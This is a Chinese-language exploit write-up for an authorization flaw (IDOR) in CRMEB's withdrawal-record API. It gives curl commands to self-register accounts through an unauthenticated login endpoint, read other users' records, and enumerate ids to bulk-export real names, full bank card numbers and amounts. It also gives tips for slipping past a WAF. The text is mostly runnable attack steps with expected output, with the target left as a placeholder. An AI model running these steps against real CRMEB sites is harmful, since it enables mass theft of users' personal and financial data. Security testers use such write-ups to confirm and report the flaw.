# CRMEB /api/user/extract/detail/{id} 横向越权（IDOR）

## 结论
提现/佣金结算记录详情接口 `GET /api/user/extract/detail/{id}` 仅校验 `X-Token` 是否登录，
不校验该 `extract_id` 是否属于当前 token 的 `uid`。任意普通登录用户可按自增 id
遍历读取全站用户提现记录：**实名 real_name、完整银行卡号 bank_code、提现单号
extract_sn、金额 extract_price、开户行 bank_name、归属 uid**。

## 前置条件
- 任意一个普通用户 JWT：CRMEB 常见免校验注册入口
  `POST /api/auth/apple`，body 可为空 `{}` 或带任意 `{"openId":"...","unionId":"..."}`，
  回显 `data.token` + `data.user.uid`（实测空 body 与带 openId 各得一个不同 uid）。
- 请求头：`X-Token: Bearer <JWT>`（注意不是 Authorization）。
- 已知或可遍历的数字 `extract_id`（从 1 递增）。

## 复现步骤

### 0) 拿两个互不相同的普通账号（关键：必须是双号，单号不能定性）
```bash
# A
curl -sS --noproxy '*' -X POST 'https://<target>/api/auth/apple' \
  -H 'Content-Type: application/json' -d '{}'
# → {"status":200,"data":{"token":"<A_JWT>","user":{"uid":<UID_A>}}}

# B
curl -sS --noproxy '*' -X POST 'https://<target>/api/auth/apple' \
  -H 'Content-Type: application/json' \
  -d '{"openId":"test_abc_1","unionId":"u1"}'
# → {"status":200,"data":{"token":"<B_JWT>","user":{"uid":<UID_B>}}}
```

### 1) 阴性基线：无 token 应被拒
```bash
curl -sS --noproxy '*' 'https://<target>/api/user/extract/detail/24'
# → {"status":400,"message":"请登录"}
```

### 2) 受害者本人对照
```bash
curl -sS --noproxy '*' 'https://<target>/api/user/extract/detail/<id>' \
  -H "X-Token: Bearer <A_JWT>" -o A.json
# → 200
# {"status":200,"data":{"extract_id":<id>,"uid":<UID_A>,
#   "extract_sn":"SW...","real_name":"...","bank_code":"...",
#   "extract_price":"...","bank_name":"...","status":0}}
```

### 3) 越权读取（核心）
```bash
curl -sS --noproxy '*' 'https://<target>/api/user/extract/detail/<同一 id>' \
  -H "X-Token: Bearer <B_JWT>" -o B.json
```

判据（必须全部满足）：
- B token 返回 200，且 `data.uid` 是 **A** 的 uid，不是 B 的；
- `md5(A.json) == md5(B.json)`，或 `diff <(python3 -m json.tool A.json) <(python3 -m json.tool B.json)` 无差异
  —— 证明 B 拿到的就是 A 的私有记录，排除会话串号；
- 再用 B token 请求另一个 id，返回第三个用户的数据（证明可按 id 遍历，不是个别记录异常）。

### 4) 批量导出
`extract_id` 从 1 递增遍历，200 即存在且可读，400
`{"status":400,"message":"佣金结算记录不存在"}` 可区分存在性。

## 常见失败原因 / 注意
- 只用一个账号读到自己的记录 → 不能算越权，必须有第二个互不相同的账号并排同值。
- 走本地/平台代理改变源 IP，常被 WAF 拦成 403/空包 → 用 `--noproxy '*'` 或
  `requests(trust_env=False)` 直连。
- 请求头写成 `Authorization` → CRMEB 用户域只认 `X-Token`，会一直「请登录」。
- 自注册入口因站点配置不同可能不在 `/api/auth/apple`，可从用户端 JS/抓包确认其它免校验登录入口。

## 影响面
全站提现/佣金结算记录的 PII + 金融数据（实名 + 完整卡号 + 金额 + 单号），可按自增 id 全量枚举。
